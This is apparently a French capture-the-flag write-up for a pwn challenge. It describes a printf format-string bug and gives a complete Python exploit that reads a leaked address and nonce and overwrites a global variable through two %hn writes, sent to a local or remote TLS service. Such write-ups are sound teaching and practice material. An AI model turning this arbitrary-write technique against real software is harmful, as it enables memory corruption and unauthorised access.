# format-string-101 (pwn) — CTF national / pré-qualification

**Résumé** : `printf(buf)` sur une chaîne contrôlée par l'attaquant ; deux écritures
`%hn` placent la valeur du nonce (lue dans la bannière) dans la variable globale `auth`
pour satisfaire `auth == nonce`, ce qui déclenche l'envoi du flag par le service.

## Analyse

Fichiers : `chall` (ELF x86-64) et `chall.c`. Service « pwn-as-a-service » (un process
par connexion TCP via socat/ncat, ici en TLS côté distant). Compilé
`-no-pie -fno-stack-protector -z norelro`, donc adresses fixes et `.bss` inscriptible.

Points clés du source :

- La bannière imprime pour chaque connexion : l'adresse de `auth` (`&auth`, stable car
  no-PIE) et un **nonce 32 bits aléatoire** (`Make auth == 0x...`).
- Boucle de 16 lignes ; chaque ligne passe dans `printf(buf)` **sans format** → la
  vulnérabilité format string (lecture + écriture via `%n`).
- Condition de victoire : `auth == nonce` → le service lit `getenv("FLAG")` (par équipe,
  jamais compilé dans le binaire) et l'affiche.
- Leurre : `debug_dump()` contient un `NCTF{REDACTED}` codé en dur, jamais appelé : **ce n'est
  pas** le vrai flag (règle de l'event : un flag statique dans un artefact téléchargeable
  n'est jamais le vrai flag par équipe).

Comme le nonce change à chaque connexion, le payload doit être **construit en direct** à
partir des valeurs lues dans la bannière (un payload rejoué est inutile).

Offset trouvé localement (après recompilation de `chall.c` avec les flags de l'en-tête) :
`buf` est l'argument 6 de `printf` (`%6$p` affiche `0x4141...`).

## Exploitation

L'adresse de `auth` contient des octets nuls (`printf` couperait la chaîne) : on la place
donc **en fin** de payload, et on écrit en deux `%hn` (16 bits bas sur `auth`, 16 bits
hauts sur `auth+2`), avec des largeurs calculées à partir du nonce lu.

```python
#!/usr/bin/env python3
# format-string-101 : auth := nonce via deux écritures %hn
# usage: exploit.py HOST PORT   (remote TLS)  |  exploit.py --local ./chall
import re, socket, subprocess, sys, struct, os

S    = 8   # slot pile où atterrit &auth (buf[8*S])
ARG0 = 6   # index printf de buf[0] (vérifié: %6$p -> AAAAAAAA)

def build(auth, nonce):
    lo, hi = nonce & 0xffff, nonce >> 16
    w1 = lo or 65536                      # count1 >= 1
    w2 = ((hi - w1) % 65536) or 65536     # w1 + w2 == hi (mod 65536)
    text = b"%%%dc%%%d$hn%%%dc%%%d$hn" % (w1, ARG0 + S, w2, ARG0 + S + 1)
    assert len(text) <= 8 * S
    body = text + b"A" * (8 * S - len(text))
    body += struct.pack("<Q", auth) + struct.pack("<Q", auth + 2)
    assert b"\n" not in body and len(body) < 255
    return body + b"\n"

def parse(banner):
    auth  = int(re.search(r"lives at (0x[0-9a-fA-F]+)", banner).group(1), 16)
    nonce = int(re.search(r"Make auth == (0x[0-9a-fA-F]+)", banner).group(1), 16)
    return auth, nonce

def recv_banner(readbyte):
    b = b""
    while b"> " not in b:
        c = readbyte()
        if not c: raise SystemExit("connexion fermée dans la bannière")
        b += c
    return b

if sys.argv[1] == "--local":
    p = subprocess.Popen([sys.argv[2]], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                         env=dict(os.environ, FLAG=os.environ.get("FLAG", "NCTF{REDACTED}")))
    banner = recv_banner(lambda: p.stdout.read(1))
    out, _ = p.communicate(build(*parse(banner.decode())))
    print(out.decode(errors="replace")[-400:])
else:
    # distant : service en TLS (équivalent `ncat --ssl`), sans vérif de cert
    import ssl
    raw = socket.create_connection((sys.argv[1], int(sys.argv[2])))
    s = ssl._create_unverified_context().wrap_socket(raw, server_hostname=sys.argv[1])
    banner = recv_banner(lambda: s.recv(1))
    auth, nonce = parse(banner.decode())
    s.sendall(build(auth, nonce))
    out = b""
    while True:
        chunk = s.recv(65536)
        if not chunk: break
        out += chunk
    print(out.decode(errors="replace")[-400:])
```

Le service observe `auth == nonce`, confirme l'effet et renvoie
`[+] flag: NCTF{REDACTED}`.

## Flag

`NCTF{REDACTED}` (flag réel obtenu lors du solve, masqué ici).

> Le `NCTF{REDACTED}` présent dans `debug_dump()` est un leurre, pas le vrai flag.
